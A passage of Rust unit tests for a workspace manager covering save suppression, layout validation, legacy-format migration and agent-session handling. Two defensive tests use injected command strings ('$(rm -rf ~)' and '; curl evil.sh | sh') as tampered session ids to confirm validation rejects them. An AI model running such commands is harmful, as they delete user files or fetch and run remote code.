        folders: Vec<FolderData>,
    ) -> WorkspaceData {
        WorkspaceData {
            version: WORKSPACE_VERSION,
            agent_session_history: Default::default(),
            dismissed_worktree_paths: Vec::new(),
            projects,
            project_order: order.into_iter().map(String::from).collect(),
            service_panel_heights: HashMap::new(),
            hook_panel_heights: HashMap::new(),
            folders,
            main_window: WindowState::default(),
            extra_windows: Vec::new(),
        }
    }

    /// A throwaway Git repository plus the worktrees a test registers in it.
    struct GitFixture {
        root: PathBuf,
    }

    impl GitFixture {
        fn new() -> Self {
            let root =
                std::env::temp_dir().join(format!("okena-wt-registry-{}", uuid::Uuid::new_v4()));
            std::fs::create_dir_all(&root).expect("create fixture root");
            // Git's worktree registry reports resolved paths, and recovery
            // matches a row's path against them without touching the
            // filesystem, so that a checkout deleted from disk stays
            // sweepable. On macOS the temp directory is handed out behind a
            // symlink (`/var/folders/...` is `/private/var/folders/...`), so a
            // fixture built from it writes rows the registry can never match
            // and the recovery under test never runs. Start from the resolved
            // path, which is what a checkout anywhere else already is.
            // Resolve Windows short names too. Dunce keeps the resulting
            // drive path compatible with the Git CLI.
            let root = dunce::canonicalize(&root).expect("resolve fixture root");
            Self { root }
        }

        fn path_str<'a>(&self, path: &'a Path) -> &'a str {
            path.to_str().expect("fixture path is utf-8")
        }

        fn git(&self, args: &[&str]) {
            // The user's global config may sign commits; parallel tests then
            // all queue on one gpg-agent, which fails some of them.
            let output = std::process::Command::new("git")
                .args(["-c", "commit.gpgsign=false"])
                .args(args)
                .output()
                .expect("run git");
            assert!(
                output.status.success(),
                "git {args:?} failed: {}",
                String::from_utf8_lossy(&output.stderr)
            );
        }

        fn repo(&self, name: &str) -> PathBuf {
            let repo = self.root.join(name);
            self.git(&["init", "-b", "main", self.path_str(&repo)]);
            let path = self.path_str(&repo);
            self.git(&["-C", path, "config", "user.email", "okena@example.invalid"]);
            self.git(&["-C", path, "config", "user.name", "Okena Test"]);
            std::fs::write(repo.join("base.txt"), "base\n").expect("write base file");
            self.git(&["-C", path, "add", "base.txt"]);
            self.git(&["-C", path, "commit", "-m", "base"]);
            repo
        }

        fn add_worktree(&self, repo: &Path, branch: &str, checkout: &Path) {
            self.git(&[
                "-C",
                self.path_str(repo),
                "worktree",
                "add",
                "-b",
                branch,
                self.path_str(checkout),
            ]);
        }
    }

    impl Drop for GitFixture {
        fn drop(&mut self) {
            let _ = std::fs::remove_dir_all(&self.root);
        }
    }

    fn legacy_worktree_info(parent_id: &str, repo: &Path) -> WorktreeMetadata {
        WorktreeMetadata {
            parent_project_id: parent_id.to_string(),
            color_override: None,
            custom_name: false,
            main_repo_path: repo.to_string_lossy().into_owned(),
            worktree_path: String::new(),
            branch_name: "some-branch".to_string(),
        }
    }

    /// What the next startup sees: the bytes the save encoder wrote, parsed
    /// back through the load path's typed step.
    fn reload_saved(data: &WorkspaceData) -> WorkspaceData {
        let json = encode_workspace(data).expect("encode workspace");
        migrate_workspace(serde_json::from_str(&json).expect("decode workspace"))
    }

    #[test]
    fn a_suppressed_save_fails_instead_of_reporting_durable_success() {
        // Reported as Ok, the autosave records the version as persisted and
        // stops retrying, so every edit made after a corrupt start is lost
        // silently — including the one that recovered the workspace.
        LOADED_FROM_DEFAULT.store(true, Ordering::Relaxed);
        let data = make_workspace(vec![make_project("p1")], vec!["p1"], vec![]);

        let error = save_workspace(&data).expect_err("a blocked save must not report success");

        assert!(error.to_string().contains("workspace not saved"));
        assert!(workspace_save_suppressed());

        clear_workspace_save_suppression();
        assert!(!workspace_save_suppressed());
    }

    // === validate_workspace_data ===

    fn legacy_pane(id: &str, shell_type: ShellType) -> LayoutNode {
        LayoutNode::Terminal {
            terminal_id: Some(id.to_string()),
            minimized: false,
            detached: false,
            shell_type,
            zoom_level: 1.0,
            agent: false,
            pending_agent_resume: None,
            start_page: None,
        }
    }

    fn legacy_session(children: Vec<LayoutNode>) -> ProjectData {
        let mut session = make_project("s");
        session.custom_session = Some("Session".to_string());
        session.default_shell = Some(ShellType::Custom {
            path: "claude".to_string(),
            args: vec!["Do the task".to_string()],
        });
        session.layout = Some(LayoutNode::Split {
            direction: crate::state::SplitDirection::Horizontal,
            sizes: vec![50.0; children.len()],
            children,
        });
        session
    }

    fn agent_of(data: &WorkspaceData) -> Option<String> {
        data.projects[0].layout.as_ref()?.agent_terminal_id()
    }

    #[test]
    fn a_session_saved_before_agent_panes_gets_its_first_pane_as_the_agent() {
        let mut data = make_workspace(
            vec![legacy_session(vec![
                legacy_pane("a", ShellType::Default),
                legacy_pane("b", ShellType::Default),
            ])],
            vec!["s"],
            vec![],
        );
        validate_workspace_data(&mut data, false, SessionBackend::None);
        assert_eq!(agent_of(&data).as_deref(), Some("a"));
        // Exactly one: the other pane is an ordinary terminal from now on.
        let session = &data.projects[0];
        assert_eq!(session.terminal_shell("b"), ShellType::Default);
    }

    #[test]
    fn a_resumed_legacy_session_keeps_the_pane_its_agent_was_resumed_in() {
        let resumed = ShellType::Custom {
            path: "claude".to_string(),
            args: vec!["--resume".to_string(), "abc".to_string()],
        };
        let mut data = make_workspace(
            vec![legacy_session(vec![
                legacy_pane("a", ShellType::Default),
                legacy_pane("b", resumed),
            ])],
            vec!["s"],
            vec![],
        );
        validate_workspace_data(&mut data, false, SessionBackend::None);
        assert_eq!(agent_of(&data).as_deref(), Some("b"));
    }

    #[test]
    fn ordinary_projects_are_not_given_an_agent_pane() {
        let mut project = make_project("p");
        project.default_shell = Some(ShellType::Custom {
            path: "/bin/fish".to_string(),
            args: Vec::new(),
        });
        let mut data = make_workspace(vec![project], vec!["p"], vec![]);
        validate_workspace_data(&mut data, false, SessionBackend::None);
        assert_eq!(
            data.projects[0]
                .layout
                .as_ref()
                .and_then(LayoutNode::agent_terminal_path),
            None
        );
    }

    #[test]
    fn validate_orphaned_project_added_to_order() {
        let mut data = make_workspace(
            vec![make_project("p1"), make_project("p2")],
            vec!["p1"], // p2 is orphaned
            vec![],
        );
        validate_workspace_data(&mut data, false, SessionBackend::None);
        assert!(data.project_order.contains(&"p2".to_string()));
    }

    #[test]
    fn validate_stale_folder_refs_removed() {
        let mut data = make_workspace(
            vec![make_project("p1")],
            vec!["f1", "p1"],
            vec![FolderData {
                space_id: okena_core::spaces::default_space_id(),
                id: "f1".to_string(),
                name: "Folder".to_string(),
                project_ids: vec!["p1".to_string(), "deleted_project".to_string()],
                folder_color: FolderColor::default(),
            }],
        );
        validate_workspace_data(&mut data, false, SessionBackend::None);
        assert_eq!(data.folders[0].project_ids, vec!["p1".to_string()]);
    }

    #[test]
    fn validate_invalid_folder_id_removed_from_order() {
        let mut data = make_workspace(
            vec![make_project("p1")],
            vec!["nonexistent_folder", "p1"],
            vec![],
        );
        validate_workspace_data(&mut data, false, SessionBackend::None);
        assert!(
            !data
                .project_order
                .contains(&"nonexistent_folder".to_string())
        );
        assert!(data.project_order.contains(&"p1".to_string()));
    }

    #[test]
    fn validate_clear_terminal_ids() {
        let mut project = make_project("p1");
        project.layout = Some(LayoutNode::Terminal {
            terminal_id: Some("tid1".to_string()),
            start_page: None,
            pending_agent_resume: None,
            minimized: true,
            detached: true,
            shell_type: okena_terminal::shell_config::ShellType::Default,
            zoom_level: 1.0,
            agent: false,
        });
        project
            .service_terminals
            .insert("web".to_string(), "svc-term-1".to_string());
        let mut data = make_workspace(vec![project], vec!["p1"], vec![]);
        validate_workspace_data(&mut data, true, SessionBackend::None);

        let layout = data.projects[0].layout.as_ref().unwrap();
        match layout {
            LayoutNode::Terminal {
                terminal_id,
                minimized,
                detached,
                ..
            } => {
                assert!(terminal_id.is_none());
                assert!(!minimized);
                assert!(!detached);
            }
            _ => panic!("Expected terminal"),
        }
        assert!(data.projects[0].service_terminals.is_empty());
    }

    fn agent_session(session_id: &str) -> okena_core::agent_session::AgentSession {
        okena_core::agent_session::AgentSession {
            agent: "claude-code".to_string(),
            session_id: session_id.to_string(),
            transcript_path: None,
        }
    }

    const UUID_A: &str = "3b9c1f2a-4d5e-6f70-8a9b-0c1d2e3f4a5b";
    const UUID_B: &str = "11111111-2222-3333-4444-555555555555";

    /// A split with two panes, ids `tid0` / `tid1` at paths `[0]` / `[1]`.
    fn split_project(id: &str) -> ProjectData {
        use crate::state::SplitDirection;
        let mut project = make_project(id);
        project.layout = Some(LayoutNode::Split {
            direction: SplitDirection::Horizontal,
            sizes: vec![50.0, 50.0],
            children: vec![
                LayoutNode::Terminal {
                    terminal_id: Some("tid0".to_string()),
                    start_page: None,
                    pending_agent_resume: None,
                    minimized: false,
                    detached: false,
                    shell_type: okena_terminal::shell_config::ShellType::Default,
                    zoom_level: 1.0,
                    agent: false,
                },
                LayoutNode::Terminal {
                    terminal_id: Some("tid1".to_string()),
                    start_page: None,
                    pending_agent_resume: None,
                    minimized: false,
                    detached: false,
                    shell_type: okena_terminal::shell_config::ShellType::Default,
                    zoom_level: 1.0,
                    agent: false,
                },
            ],
        });
        project
    }

    #[test]
    fn validate_preserves_agent_sessions_on_their_leaves() {
        let mut project = split_project("p1");
        project
            .agent_sessions
            .insert("tid1".to_string(), agent_session(UUID_A));
        let mut data = make_workspace(vec![project], vec!["p1"], vec![]);

        validate_workspace_data(&mut data, true, SessionBackend::None);

        let project = &data.projects[0];
        assert!(project.agent_sessions.is_empty());
        assert_eq!(
            project
                .layout
                .as_ref()
                .unwrap()
                .get_at_path(&[1])
                .unwrap()
                .pending_agent_resume(),
            Some(&agent_session(UUID_A))
        );
        assert!(
            project
                .layout
                .as_ref()
                .unwrap()
                .get_at_path(&[0])
                .unwrap()
                .pending_agent_resume()
                .is_none()
        );
        assert_eq!(
            data.agent_session_history.sessions(),
            &[agent_session(UUID_A)]
        );

        data.projects.clear();
        data.project_order.clear();
        let mut restored: WorkspaceData =
            serde_json::from_str(&serde_json::to_string(&data).unwrap()).unwrap();
        validate_workspace_data(&mut restored, true, SessionBackend::None);
        assert_eq!(
            restored.agent_session_history.sessions(),
            &[agent_session(UUID_A)]
        );
    }

    #[test]
    fn validate_keeps_agent_sessions_when_ids_survive() {
        let mut project = split_project("p1");
        project
            .agent_sessions
            .insert("tid1".to_string(), agent_session(UUID_A));
        let mut data = make_workspace(vec![project], vec!["p1"], vec![]);

        // A session backend keeps terminal ids, so the pane re-attaches to a
        // live agent — nothing to re-key and nothing to resume.
        validate_workspace_data(&mut data, false, SessionBackend::None);

        let project = &data.projects[0];
        assert_eq!(
            project.agent_sessions.get("tid1"),
            Some(&agent_session(UUID_A))
        );
        assert!(
            project
                .layout
                .as_ref()
                .unwrap()
                .get_at_path(&[1])
                .unwrap()
                .pending_agent_resume()
                .is_none()
        );
    }

    #[test]
    fn validate_drops_orphaned_and_tampered_agent_sessions() {
        let mut project = split_project("p1");
        project
            .agent_sessions
            .insert("tid1".to_string(), agent_session(UUID_B));
        // A pane that no longer exists in the layout.
        project
            .agent_sessions
            .insert("ghost".to_string(), agent_session(UUID_A));
        // A hand-edited workspace.json smuggling a command in as a session id.
        project
            .agent_sessions
            .insert("tid0".to_string(), agent_session("$(rm -rf ~)"));
        let mut data = make_workspace(vec![project], vec!["p1"], vec![]);

        validate_workspace_data(&mut data, false, SessionBackend::None);

        let project = &data.projects[0];
        assert_eq!(project.agent_sessions.len(), 1);
        assert!(project.agent_sessions.contains_key("tid1"));
    }

    #[test]
    fn validate_does_not_queue_a_resume_for_a_tampered_session() {
        let mut project = split_project("p1");
        project
            .agent_sessions
            .insert("tid1".to_string(), agent_session("; curl evil.sh | sh"));
        let mut data = make_workspace(vec![project], vec!["p1"], vec![]);

        validate_workspace_data(&mut data, true, SessionBackend::None);

        assert!(
            data.projects[0]
                .layout
                .as_ref()
                .unwrap()
                .get_at_path(&[1])
                .unwrap()
                .pending_agent_resume()
                .is_none()
        );
        assert!(data.projects[0].agent_sessions.is_empty());
    }

    #[test]
    fn validate_preserves_hook_terminal_ids() {
        use crate::state::{HookTerminalEntry, HookTerminalStatus, SplitDirection};

        let mut project = make_project("p1");
        project.layout = Some(LayoutNode::Split {
            direction: SplitDirection::Horizontal,
            sizes: vec![0.7, 0.3],
            children: vec![
                LayoutNode::Terminal {
                    terminal_id: Some("regular-term".to_string()),
                    start_page: None,
                    pending_agent_resume: None,
                    minimized: false,
                    detached: false,
                    shell_type: okena_terminal::shell_config::ShellType::Default,
                    zoom_level: 1.0,
                    agent: false,
                },
                LayoutNode::Terminal {
                    terminal_id: Some("hook-term".to_string()),
                    start_page: None,
                    pending_agent_resume: None,
                    minimized: false,
                    detached: false,
                    shell_type: okena_terminal::shell_config::ShellType::Default,
                    zoom_level: 1.0,
                    agent: false,
                },
            ],
        });
        project.hook_terminals.insert(
            "hook-term".to_string(),
            HookTerminalEntry {
                label: "on_project_open".to_string(),
                status: HookTerminalStatus::Running,
                hook_type: "on_project_open".to_string(),
                command: "echo hello".to_string(),
                cwd: "/tmp".to_string(),
                finished_at: None,
            },
        );

        let mut data = make_workspace(vec![project], vec!["p1"], vec![]);
        validate_workspace_data(&mut data, true, SessionBackend::None);

        let layout = data.projects[0].layout.as_ref().unwrap();
        match layout {
            LayoutNode::Split { children, .. } => {
                // Regular terminal should have its ID cleared
                if let LayoutNode::Terminal { terminal_id, .. } = &children[0] {
                    assert!(
                        terminal_id.is_none(),
                        "regular terminal ID should be cleared"
                    );
                }
                // Hook terminal should keep its ID
                if let LayoutNode::Terminal { terminal_id, .. } = &children[1] {
                    assert_eq!(
                        terminal_id.as_deref(),
                        Some("hook-term"),
                        "hook terminal ID should be preserved"
                    );
                }
            }
            _ => panic!("Expected split"),
        }

        // Hook terminal entry should still exist with status reset to Succeeded
        let entry = &data.projects[0].hook_terminals["hook-term"];
        assert_eq!(entry.status, HookTerminalStatus::Succeeded);
        assert_eq!(entry.label, "on_project_open");
    }

    #[test]
    fn validate_layout_normalization() {
        let mut project = make_project("p1");
        // Single-child split should normalize to just the child
        project.layout = Some(LayoutNode::Split {
            direction: SplitDirection::Horizontal,
            sizes: vec![100.0],
            children: vec![LayoutNode::new_terminal()],
        });
        let mut data = make_workspace(vec![project], vec!["p1"], vec![]);
        validate_workspace_data(&mut data, false, SessionBackend::None);

        assert!(matches!(
            data.projects[0].layout,
            Some(LayoutNode::Terminal { .. })
        ));
    }

    #[test]
    fn validate_combined_issues() {
        let mut data = make_workspace(
            vec![make_project("p1"), make_project("p2"), make_project("p3")],
            vec!["bad_folder", "p1"], // p2, p3 orphaned; bad_folder invalid
            vec![FolderData {
                space_id: okena_core::spaces::default_space_id(),
                id: "f1".to_string(),
                name: "Folder".to_string(),
                project_ids: vec!["p3".to_string(), "deleted".to_string()],
                folder_color: FolderColor::default(),
            }],
        );
        // Note: f1 is in folders but not in project_order
        data.project_order.push("f1".to_string());

        validate_workspace_data(&mut data, false, SessionBackend::None);

        // bad_folder should be removed (not a valid project or folder)
        assert!(!data.project_order.contains(&"bad_folder".to_string()));
        // p2 should be added (orphaned, not in any folder)
        assert!(data.project_order.contains(&"p2".to_string()));
        // f1 should remain (valid folder)
        assert!(data.project_order.contains(&"f1".to_string()));
        // Stale ref 'deleted' removed from folder
        assert_eq!(data.folders[0].project_ids, vec!["p3".to_string()]);
    }

    // === migrate_workspace ===

    #[test]
    fn migrate_v0_bumps_to_current_version() {
        let data = WorkspaceData {
            version: 0,
            agent_session_history: Default::default(),
            dismissed_worktree_paths: Vec::new(),
            projects: vec![],
            project_order: vec![],
            service_panel_heights: HashMap::new(),
            hook_panel_heights: HashMap::new(),
            folders: vec![],
            main_window: WindowState::default(),
            extra_windows: Vec::new(),
        };
        let migrated = migrate_workspace(data);
        assert_eq!(migrated.version, WORKSPACE_VERSION);
    }

    #[test]
    fn loading_drops_branches_sessions_picked_up_from_a_shared_checkout() {
        let pushed = |branches: &[&str]| {
            serde_json::json!({
                "pushed_branches": branches.iter().map(|b| serde_json::json!({
                    "project": "repo", "repo_path": "/r", "branch": b,
                })).collect::<Vec<_>>(),
                "tracked_prs": branches.iter().enumerate().map(|(n, b)| serde_json::json!({
                    "project": "repo", "repo_path": "/r", "branch": b,
                    "number": n + 1, "url": format!("https://x/pull/{b}"), "state": "Open",
                })).collect::<Vec<_>>(),
            })
        };
        let session = |id: &str, path: &str, branches: &[&str]| {
            serde_json::json!({
                "id": id, "name": id, "path": path, "layout": null,
                "custom_session": id, "agent": pushed(branches),
            })
        };
        let json = serde_json::json!({
            "version": WORKSPACE_VERSION,
            "projects": [
                { "id": "repo", "name": "repo", "path": "/r", "layout": null },
                // Two sessions in the repo's main checkout: `other` was
                // checked out there and both recorded it; `mine` only one.
                session("a", "/r", &["other", "mine"]),
                session("b", "/r", &["other"]),
                // A session in a checkout of its own keeps everything.
                session("c", "/elsewhere", &["other"]),
            ],
            "project_order": ["repo"],
        });
        let data: WorkspaceData = serde_json::from_value(json).unwrap();
        assert!(data.projects[1].is_any_agent_session(), "fixture is a session");
        let migrated = migrate_workspace(data);
        assert_eq!(migrated.version, WORKSPACE_VERSION);
        let branches = |id: &str| {
            let agent = migrated.projects.iter().find(|p| p.id == id).unwrap().agent.as_ref().unwrap();
            let pushed: Vec<_> = agent.pushed_branches.iter().map(|b| b.branch.clone()).collect();
            let prs: Vec<_> = agent.tracked_prs.iter().filter_map(|t| t.branch.clone()).collect();
            (pushed, prs)
        };
        assert_eq!(branches("a"), (vec!["mine".to_string()], vec!["mine".to_string()]));
        assert_eq!(branches("b"), (vec![], vec![]));
        assert_eq!(branches("c"), (vec!["other".to_string()], vec!["other".to_string()]));
    }

    #[test]
    fn legacy_v1_folder_collapsed_folds_into_main_window() {
        // Legacy v1 file has `collapsed: true` on a folder. The JSON-level
        // pre-migration must move that flag into
        // `main_window.folder_collapsed` so per-window collapsed state is
        // preserved across the schema bump.
        let json = r#"{
            "version": 1,
            "projects": [],
            "project_order": [],
            "folders": [
                {
                    "id": "f1",
                    "name": "F",
                    "project_ids": [],
                    "collapsed": true
                }
            ]
        }"#;
        let migrated_json = migrate_legacy_json(json).expect("migrate_legacy_json must succeed");
        let data: WorkspaceData = serde_json::from_str(&migrated_json).unwrap();
        let migrated = migrate_workspace(data);
        assert_eq!(migrated.version, WORKSPACE_VERSION);
        assert_eq!(
            migrated.main_window.folder_collapsed.get("f1").copied(),
            Some(true),
            "legacy collapsed=true must land in main_window.folder_collapsed",
        );
    }

    #[test]
    fn legacy_v1_show_in_overview_folds_into_main_window() {
        // Legacy v1 file has `show_in_overview: false` on a project. The
        // JSON-level pre-migration must add that project's id to
        // `main_window.hidden_project_ids` so user-hidden projects stay
        // hidden across the schema bump.
        let json = r#"{
            "version": 1,
            "projects": [
                {
                    "id": "p1",
                    "name": "Hidden",
                    "path": "/tmp",
                    "layout": null,
                    "show_in_overview": false
                }
            ],
            "project_order": ["p1"]
        }"#;
        let migrated_json = migrate_legacy_json(json).expect("migrate_legacy_json must succeed");
        let data: WorkspaceData = serde_json::from_str(&migrated_json).unwrap();
        let migrated = migrate_workspace(data);
        assert_eq!(migrated.version, WORKSPACE_VERSION);
        assert!(
            migrated.main_window.hidden_project_ids.contains("p1"),
            "legacy show_in_overview=false must fold into main_window.hidden_project_ids",
        );
    }

    #[test]
    fn legacy_v1_is_visible_alias_folds_into_main_window() {
        // Older files could write the former visibility field using the
        // `is_visible` alias. It must migrate identically to
        // `show_in_overview` before typed deserialization drops the key.
        let json = r#"{
            "version": 1,
            "projects": [
                {
                    "id": "p1",
                    "name": "Hidden",
                    "path": "/tmp",
                    "layout": null,
                    "is_visible": false
                }
            ],
            "project_order": ["p1"]
        }"#;
        let migrated_json = migrate_legacy_json(json).expect("migrate_legacy_json must succeed");
        let data: WorkspaceData = serde_json::from_str(&migrated_json).unwrap();
        let migrated = migrate_workspace(data);
        assert_eq!(migrated.version, WORKSPACE_VERSION);
        assert!(
            migrated.main_window.hidden_project_ids.contains("p1"),
            "legacy is_visible=false must fold into main_window.hidden_project_ids",
        );
    }

    #[test]
    fn legacy_v1_top_level_project_widths_folds_into_main_window() {
        // Legacy v1 file has a top-level `project_widths` map. The
        // JSON-level pre-migration must move it into
        // `main_window.project_widths` so user-set column widths survive
        // the schema bump.
        let json = r#"{
            "version": 1,
            "projects": [],
            "project_order": [],
            "project_widths": {"p1": 60.0, "p2": 40.0}
        }"#;
        let migrated_json = migrate_legacy_json(json).expect("migrate_legacy_json must succeed");
        let data: WorkspaceData = serde_json::from_str(&migrated_json).unwrap();
        let migrated = migrate_workspace(data);
        assert_eq!(migrated.version, WORKSPACE_VERSION);
        assert_eq!(
            migrated.main_window.project_widths.get("p1").copied(),
            Some(60.0)
        );
        assert_eq!(
            migrated.main_window.project_widths.get("p2").copied(),
            Some(40.0)
        );
    }

    #[test]
    fn legacy_exported_workspace_folds_nested_workspace_fields() {
        let json = r#"{
            "version": 1,
            "exported_at": "2026-05-12T00:00:00Z",
            "workspace": {
                "version": 1,
                "projects": [
                    {
                        "id": "p1",
                        "name": "Hidden",
                        "path": "/tmp",
                        "layout": null,
                        "show_in_overview": false
                    }
                ],
                "project_order": ["p1"],
                "folders": [
                    {
                        "id": "f1",
                        "name": "F",
                        "project_ids": ["p1"],
                        "collapsed": true
                    }
                ],
                "project_widths": {"p1": 60.0}
            }
        }"#;
        let migrated_json = migrate_legacy_json(json).expect("migrate_legacy_json must succeed");
        let exported: ExportedWorkspace = serde_json::from_str(&migrated_json).unwrap();
        let migrated = migrate_workspace(exported.workspace);

        assert_eq!(migrated.version, WORKSPACE_VERSION);
        assert!(migrated.main_window.hidden_project_ids.contains("p1"));
        assert_eq!(
            migrated.main_window.folder_collapsed.get("f1").copied(),
            Some(true)
        );
        assert_eq!(
            migrated.main_window.project_widths.get("p1").copied(),
            Some(60.0)
        );
    }

    #[test]
    fn legacy_v1_full_pipeline_migrates_all_fields_into_main_window() {
        // Stands in for the manual "launch with a v1 workspace.json" check.
        // Combines all four legacy fields (show_in_overview, is_visible,
        // FolderData.collapsed, top-level project_widths) on a workspace
        // with real projects + folders, runs the full load pipeline
        // (migrate_legacy_json -> serde::from_str -> migrate_workspace ->
        // validate_workspace_data) and asserts every legacy value lands
        // on main_window with no residue at the legacy locations.
        let legacy_json = r#"{
            "version": 1,
            "projects": [
                {
                    "id": "visible",
                    "name": "Visible",
                    "path": "/tmp/visible",
                    "layout": null
                },
                {
                    "id": "hidden_show_in_overview",
                    "name": "Hidden via show_in_overview",
                    "path": "/tmp/hidden1",
                    "layout": null,
                    "show_in_overview": false
                },
                {
                    "id": "hidden_is_visible",
                    "name": "Hidden via is_visible alias",
                    "path": "/tmp/hidden2",
                    "layout": null,
                    "is_visible": false
                }
            ],
            "project_order": ["folder1", "visible", "hidden_show_in_overview", "hidden_is_visible"],
            "folders": [
                {
                    "id": "folder1",
                    "name": "Group",
                    "project_ids": [],
                    "collapsed": true
                },
                {
                    "id": "folder2",
                    "name": "Expanded",
                    "project_ids": []
                }
            ],
            "project_widths": {
                "visible": 60.0,
                "hidden_show_in_overview": 40.0
            }
        }"#;

        let migrated_json = migrate_legacy_json(legacy_json).expect("legacy migration succeeds");
        let raw: WorkspaceData =
            serde_json::from_str(&migrated_json).expect("typed parse succeeds");
        let mut data = migrate_workspace(raw);
        validate_workspace_data(&mut data, false, SessionBackend::None);

        // Version bumped to current.
        assert_eq!(data.version, WORKSPACE_VERSION);

        // Both legacy hide flags fold into main_window.hidden_project_ids.
        assert!(
            data.main_window
                .hidden_project_ids
                .contains("hidden_show_in_overview")
        );
        assert!(
            data.main_window
                .hidden_project_ids
                .contains("hidden_is_visible")
        );
        assert!(!data.main_window.hidden_project_ids.contains("visible"));

        // FolderData.collapsed folds into main_window.folder_collapsed; only
        // the explicitly-collapsed folder appears (absence == expanded).
        assert_eq!(
            data.main_window.folder_collapsed.get("folder1").copied(),
            Some(true)
        );
        assert!(!data.main_window.folder_collapsed.contains_key("folder2"));

        // Top-level project_widths folds into main_window.project_widths.
        assert_eq!(
            data.main_window.project_widths.get("visible").copied(),
            Some(60.0)
        );
        assert_eq!(
            data.main_window
                .project_widths
                .get("hidden_show_in_overview")
                .copied(),
            Some(40.0),
        );

        // Extras default empty -- legacy files have no extras section.
        assert!(data.extra_windows.is_empty());

        // No residue at legacy locations -- the typed struct no longer has
        // those fields, but assert via a re-serialise that the saved shape
        // is clean.
        let saved = serde_json::to_string(&data).unwrap();
        let value: serde_json::Value = serde_json::from_str(&saved).unwrap();
        let obj = value.as_object().unwrap();
        assert!(
            !obj.contains_key("project_widths"),
            "no top-level project_widths after save"
        );
        let projects = obj.get("projects").and_then(|v| v.as_array()).unwrap();
        for p in projects {
            let po = p.as_object().unwrap();
            assert!(
                !po.contains_key("show_in_overview"),
                "no per-project show_in_overview after save"
            );
            assert!(
                !po.contains_key("is_visible"),
                "no per-project is_visible after save"
            );
        }
        let folders = obj.get("folders").and_then(|v| v.as_array()).unwrap();
        for f in folders {
            let fo = f.as_object().unwrap();
            assert!(
                !fo.contains_key("collapsed"),
                "no per-folder collapsed after save"
            );
        }
    }

    #[test]
    fn legacy_v1_migration_is_idempotent_across_save_reload() {
        // A v1 file migrated, serialized (as save would), then run through the
        // full load pipeline again must be stable: the second pass over the
        // already-migrated shape is a no-op — no double-folding, no lost or
        // duplicated state. Directly pins "a save/reload cycle cannot drift or
        // drop user data after the v1->v2 migration."
        let legacy_json = r#"{
            "version": 1,
            "projects": [
                { "id": "visible", "name": "Visible", "path": "/tmp/visible", "layout": null },
                { "id": "hidden", "name": "Hidden", "path": "/tmp/hidden", "layout": null, "show_in_overview": false }
            ],
            "project_order": ["folder1", "visible", "hidden"],
            "folders": [
                { "id": "folder1", "name": "Group", "project_ids": [], "collapsed": true }
            ],
            "project_widths": { "visible": 60.0, "hidden": 40.0 }
        }"#;

        let run = |json: &str| -> WorkspaceData {
            let migrated = migrate_legacy_json(json).expect("legacy migration succeeds");
            let raw: WorkspaceData = serde_json::from_str(&migrated).expect("typed parse succeeds");
            let mut data = migrate_workspace(raw);
            validate_workspace_data(&mut data, false, SessionBackend::None);
            data
        };

        let first = run(legacy_json);
        let saved = serde_json::to_string(&first).expect("serialize migrated workspace");
        let second = run(&saved);

        // Version reached the terminal value on the first pass and stays there.
        assert_eq!(first.version, WORKSPACE_VERSION);
        assert_eq!(second.version, WORKSPACE_VERSION);

        // Per-window migrated state is identical across the reload. HashSet /
        // HashMap equality is order-independent, so this is robust to JSON key
        // ordering.
        assert_eq!(
            first.main_window.hidden_project_ids,
            second.main_window.hidden_project_ids
        );
        assert_eq!(
            first.main_window.project_widths,
            second.main_window.project_widths
        );
        assert_eq!(
            first.main_window.folder_collapsed,
            second.main_window.folder_collapsed
        );
        assert_eq!(
            first.main_window.folder_filter,
            second.main_window.folder_filter
        );

        // The underlying workspace shape (projects, folders, order) is preserved.
        let ids1: std::collections::HashSet<&str> =
            first.projects.iter().map(|p| p.id.as_str()).collect();
        let ids2: std::collections::HashSet<&str> =
            second.projects.iter().map(|p| p.id.as_str()).collect();
        assert_eq!(ids1, ids2);
        assert_eq!(first.folders.len(), second.folders.len());
        assert_eq!(first.project_order, second.project_order);
    }

    #[test]
    fn migrate_current_version_noop() {
        let data = WorkspaceData {
            version: WORKSPACE_VERSION,
            agent_session_history: Default::default(),
            dismissed_worktree_paths: Vec::new(),
            projects: vec![],
            project_order: vec![],
            service_panel_heights: HashMap::new(),
            hook_panel_heights: HashMap::new(),
            folders: vec![],
            main_window: WindowState::default(),
            extra_windows: Vec::new(),
        };
        let migrated = migrate_workspace(data);
        assert_eq!(migrated.version, WORKSPACE_VERSION);
    }

    // === Serialization ===

    #[test]
    fn agent_sessions_round_trip_and_tolerate_an_old_file() {
        let mut project = make_project("p1");
        project
            .agent_sessions
            .insert("tid1".to_string(), agent_session(UUID_A));
        let data = make_workspace(vec![project], vec!["p1"], vec![]);

        let json = serde_json::to_string(&data).expect("serialize");
        let back: WorkspaceData = serde_json::from_str(&json).expect("deserialize");
        assert_eq!(
            back.projects[0].agent_sessions.get("tid1"),
            Some(&agent_session(UUID_A)),
            "a persisted session must survive the round trip — it is the whole point of storing it"
        );

        // A workspace.json written before the field existed must still load.
        let value: serde_json::Value = serde_json::from_str(&json).expect("as value");
        let mut value = value;
        value["projects"][0]
            .as_object_mut()
            .expect("project object")
            .remove("agent_sessions");
        let old: WorkspaceData = serde_json::from_value(value).expect("old file still loads");
        assert!(old.projects[0].agent_sessions.is_empty());
    }

    #[test]
    fn pending_agent_resume_survives_save_and_repeated_load() {
        let mut project = split_project("p1");
        project
            .agent_sessions
            .insert("tid1".into(), agent_session(UUID_A));
        let mut data = make_workspace(vec![project], vec!["p1"], vec![]);
        validate_workspace_data(&mut data, true, SessionBackend::None);
        for _ in 0..2 {
            data = serde_json::from_str(&serde_json::to_string(&data).unwrap()).unwrap();
            validate_workspace_data(&mut data, true, SessionBackend::None);
            assert_eq!(
                data.projects[0]
                    .layout
                    .as_ref()
                    .unwrap()
                    .get_at_path(&[1])
                    .unwrap()
                    .pending_agent_resume(),
                Some(&agent_session(UUID_A))
            );
        }
    }

    #[test]
    fn default_workspace_round_trips() {
        let data = default_workspace();
        let json = serde_json::to_string(&data).unwrap();
        let deserialized: WorkspaceData = serde_json::from_str(&json).unwrap();
        assert_eq!(deserialized.projects.len(), 1);
        assert_eq!(deserialized.project_order.len(), 1);
        assert_eq!(deserialized.version, WORKSPACE_VERSION);
    }

    #[test]
    fn load_discards_invalid_or_already_materialized_pending_resumes() {
        for (terminal_id, session_id) in [(None, "invalid"), (Some("live"), UUID_A)] {
            let mut project = make_project("p1");
            project.layout = Some(LayoutNode::Terminal {
                terminal_id: terminal_id.map(str::to_string),
                start_page: None,
                pending_agent_resume: Some(agent_session(session_id)),
                minimized: false,
                detached: false,
                shell_type: Default::default(),
                zoom_level: 1.0,
                agent: false,
            });
